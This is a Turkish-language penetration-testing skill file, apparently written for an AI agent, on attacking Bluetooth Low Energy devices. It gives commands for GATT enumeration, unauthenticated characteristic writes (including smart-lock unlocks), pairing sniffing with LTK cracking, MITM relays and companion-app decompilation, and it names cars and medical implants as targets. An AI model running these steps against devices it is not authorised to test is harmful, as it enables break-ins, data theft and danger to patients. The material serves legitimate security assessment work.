---
name: offensive-bluetooth-ble
description: "Bluetooth Low Energy (BLE) saldırı metodolojisi — GATT numaralandırma, kimlik doğrulamasız karakteristik okuma/yazma, eşleştirme seviyesini düşürme (Just Works zorlama), LE Secure Connections atlatma, aktif röle ile MITM, Sniffle (TI CC1352) / Ubertooth / Frontline ile paket dinleme, şifreleme anahtarı çıkarma (LE Legacy Pairing kırılabilir, LE Secure Connections güçlü), yakınlık kimlik doğrulaması suistimali (araçlar, kilitler) ve yardımcı uygulama güven analizi. IoT BLE cihazları, akıllı kilitler, fitness takipçileri, tıbbi cihazlar, BLE işaretçileri veya BLE üzerinden eşleşen tüm cihazlar için kullanılır."
---

# Bluetooth Low Energy (BLE) Saldırıları

BLE cihazları GATT (Generic Attribute Profile) üzerinden iletişim kurar — bu servisler, karakteristikler ve tanımlayıcılardan oluşan hiyerarşik bir yapıdır. Birçok cihaz, BLE bağlantısının kendisini doğrudan güven sınırı olarak kabul eder ve yakındaki herhangi bir cihaz tarafından okunabilen veya yazılabilen karakteristikler üzerinde yetkili işlemleri savunmasız bırakır.

## Hızlı İş Akışı

1. Cihazın GATT ağacını keşfedin ve numaralandırın
2. Kimlik doğrulama olmadan okuma/yazma/bildirim (notify) için her karakteristiği test edin
3. Eşleştirme yöntemini inceleyin — Just Works = MITM koruması yok demektir
4. Just Works ise, trafiği yakalamak / enjekte etmek için eşleştirme sırasında MITM uygulayın
5. Özel komut formatları için cihazın mobil yardımcı uygulamasını (companion app) tersine mühendislikle analiz edin

---

## Keşif + GATT Numaralandırması

```bash
# bettercap (etkileşimli mod)
sudo bettercap -eval "ble.recon on; events.show 60; ble.show"

# Veya bilinen MAC adresine sahip bir cihaza bağlanma
sudo bettercap -eval "ble.recon on; ble.enum AA:BB:CC:DD:EE:FF"

# bluetoothctl
bluetoothctl
> scan on
> connect AA:BB:CC:DD:EE:FF
> menu gatt
> list-attributes

# gatttool (eski ama hala çalışır)
gatttool -b AA:BB:CC:DD:EE:FF -I
> connect
> primary           # servisleri listele
> char-desc         # karakteristikleri listele
> char-read-uuid <uuid>
> char-write-req <handle> <hex>
```

GATT servisleri, Bluetooth SIG tarafından tanımlanan servisler (pil seviyesi, kalp atış hızı vb.) için 16-bit UUID'ler; üreticiye özel servisler için ise 128-bit UUID'ler kullanır. Özel 128-bit UUID'ler üreticiye özgü kritik komutların barındığı alandır — bu alan temel saldırı yüzeyinizi oluşturur.

## Karakteristiklerde Yetkisiz Okuma/Yazma (Auth-Free Read/Write)

Okuma/yazma/bildirim (read/write/notify) olarak işaretlenmiş her karakteristiği test edin:

```bash
# Tüm okunabilir karakteristikleri oku
for h in $(gatttool -b <MAC> --primary | awk '{print $5}'); do
  echo "=== Handle $h ==="
  gatttool -b <MAC> --char-read --handle=$h
done

# Yazılabilir karakteristiklere özel değerler yaz
gatttool -b <MAC> --char-write-req --handle=0x0010 --value=0x01
```

Tüketici BLE cihazlarında yaygın bulgular:
- Kapı kilitleri: `unlock` karakteristiği herhangi bir yetkisiz yazma işlemini kabul eder
- Akıllı ampuller: Parlaklık/renk herhangi bir cihazdan yazılabilir
- Giyilebilir cihazlar: PIN/kilit durumu okunabilir
- BLE işaretçileri (beacons): Herhangi bir cihazdan yeniden yapılandırılabilir

## Eşleştirme Yöntemini Belirleme

```bash
# Bluetoothctl ilk eşleştirme denemesinde eşleştirme yöntemini gösterir
bluetoothctl
> pair AA:BB:CC:DD:EE:FF
# Şunlara dikkat edin: "Confirm passkey", "Display passkey" veya hiçbir onay istememesi = Just Works
```

| Yöntem | Güvenlik Düzeyi | Saldırı Vektörü |
|---|---|---|
| Just Works | Yok — her şeyi doğrular | Eşleştirme sırasında doğrudan MITM |
| Numeric Comparison | Kullanıcı 6 haneli kodu onaylar | Yalnızca arayüz manipülasyonu; kriptografik olarak güçlü |
| Passkey Entry | 6 haneli kod girilir veya gösterilir | Bazı varyantlarda parola deneme (brute-force) ile kırılabilir |
| Out of Band (OOB) | NFC / QR kod değişimi | BLE saldırganı için kapsam dışı |

**LE Legacy Pairing**, yakalanan eşleştirme paketlerinden kırılabilen bir Geçici Anahtar (TK) türetimi kullanır. **LE Secure Connections** (Bluetooth 4.2+), ECDH kullanır ve Just Works zorlanmadığı sürece güçlüdür.

## Eşleştirme Trafiğini Dinleme (Sniffing)

```bash
# TI CC1352 tabanlı: Sniffle (modern, çok kanallı)
sudo Sniffle -c 37,38,39 -o pairing.pcap

# Ubertooth (daha eski ancak geniş destekli)
ubertooth-btle -f -c pairing.pcap

# Ardından Wireshark'ta crackle ile çözün
crackle -i pairing.pcap -o decrypted.pcap
# Crackle, kısa parola veya Just Works içeren LE Legacy Pairing TK tahminini otomatik yapar
```

Just Works içeren LE Legacy Pairing için crackle, LTK anahtarını saniyeler içinde çözer. LE Secure Connections için ise crackle "güçlü anahtar ile şifrelenmiş, kurtarılamadı" yanıtını döner.

## Eşleştirme Sırasında Aktif MITM

```bash
# btproxy / mirage-action-with-mitm — hedef cihaz ile kurbanın telefonu arasında röle kurma
mirage-action-with-mitm
# Veya:
git clone https://github.com/Charmve/btproxy
sudo python btproxy.py
```

Eşleştirme Just Works kullanıyorsa, her iki taraf için de meşru uç nokta haline gelirsiniz — GATT işlemlerini gerçek zamanlı olarak okuyabilir veya değiştirebilirsiniz.

## Mobil Yardımcı Uygulamayı Tersine Mühendislikle İnceleme

Üreticiye özel karakteristik formatları mobil uygulama kodunun içindedir:

```bash
# APK'yı cihazdan çekin
adb pull /data/app/com.vendor.app/base.apk

# Decompile edin
jadx -d app_src base.apk

# BLE yazma işlemlerini arayın
grep -r "writeCharacteristic\|GATT_CHARACTERISTIC" app_src/

# Uygulamanın yazdığı baytları havada yakalanan verilerle karşılaştırın
```

Daha derin mobil analiz adımları için `offensive-mobile` yeteneğine başvurun.

## Belirli Cihaz Sınıfları

### Akıllı Kilitler

- Yetkisiz yazma için `unlock` karakteristiğini test edin
- Değişen belirtecin (rolling token) yeniden oynatılabilir (replay) olup olmadığını test edin (zaman penceresi içinde yakala ve yeniden gönder)
- Firmware içinde sabit kodlanmış (hardcoded) LTK olup olmadığını kontrol edin (çip dökümü + ikili analiz — bkz. `offensive-iot`)

### Otomobiller (BLE Telefon-Anahtar Sistemleri)

- Röle saldırıları (iki SDR donanımlı röle ile menzili uzatma, Tesla 2022 araştırmaları)
- Eşleştirme durum makinesi (state-machine) mantık hataları

### Tıbbi Cihazlar

- Telemetri için sıklıkla kimlik doğrulamasız GATT kullanılır — yakın mesafeden sağlık verilerini (PHI) okuma riski
- Bazı cihazlar uzaktan yapılandırmaya izin verir (insülin pompaları, kalp pilleri — koordineli açıklama süreci dikkatle yürütülmelidir)

### İşaretçiler (iBeacon, Eddystone)

- Genellikle varsayılan parolalarla yapılandırılabilir (`0000`, `12345678`, üreticiye özel)
- Takip karmaşası yaratmak için yeniden adlandırma (rebrand) riskleri

## Tespit ve Savunma Değerlendirmeleri

- BLE ortamlarında Wi-Fi WIDS benzeri yerel bir saldırı tespit sistemi (IDS) bulunmaz
- Üretici bulut servisleri anormal karakteristik yazma kalıplarını tespit edebilir (nadir)
- Eşleştirme hatası günlükleri kullanıcıya görünür — arka arkaya çıkan Just Works istemleri şüphe uyandırabilir

## Doğrulama Kontrol Listesi

```bash
# 1. Keşif
sudo bettercap -eval "ble.recon on; events.show 60"

# 2. Bağlan ve GATT ağacını numaralandır
sudo bettercap -eval "ble.enum <MAC>"

# 3. Yetkisiz okuma/yazma için her karakteristiği yokla
for h in <handles>; do gatttool -b <MAC> --char-read --handle=$h; done

# 4. Eşleştirmeyi incele — Just Works aktif mi?
bluetoothctl pair <MAC>

# 5. Just Works ise: gerçek eşleştirme sırasında dinle, LTK'yı crackle ile kır
sudo Sniffle -c 37,38,39 -o pair.pcap
crackle -i pair.pcap

# 6. Özel komutlar için mobil uygulamayı tersine çevir
jadx -d app_src vendor.apk
```

---

## Temel Referanslar

- Sniffle: github.com/nccgroup/Sniffle
- crackle: github.com/mikeryan/crackle
- bettercap BLE modülü: bettercap.org
- Bluetooth Core Spec 5.x — Volume 3 (Host) - GATT/SMP
- "Bluetooth Low Energy Hacking" (Cap Gemini, NCC research)
- Kaynak: https://github.com/SnailSploit/offensive-checklist/blob/main/wireless.md
